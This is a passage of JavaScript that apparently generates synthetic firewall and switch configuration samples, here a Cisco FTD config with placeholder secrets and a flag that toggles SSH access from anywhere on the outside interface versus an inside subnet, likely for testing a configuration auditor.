        ": Saved", ":", ": Hardware:   FPR-2110, 6000 MB RAM", ":", "NGFW Version 7.0.1 ", "!", "hostname FTD-EXAMPLE", `enable password ${secret}1 encrypted`, `username admin password ${secret}2 encrypted`,
        `snmp-server community ${secret}3`, bad ? "ssh 0.0.0.0 0.0.0.0 outside" : "ssh 10.0.0.0 255.255.255.0 inside", "logging host inside 10.0.0.5",
      ]);
    }

    return { nxos, aoscx, aoss, comware, netgear, tplink, pfinfo, iosVersion, ftdVersion, ftdConfig, junos, edgeos, unifiJson, gaia, zyxel, panSet, fortigate, tacReport, ciscoConfig, asaConfig, showTech, sonicExp, sonicTsr, sophos, watchguard, paloalto, panLog, panSystem, pfsense, routeros };
  };
})(typeof window !== "undefined" ? window : globalThis);
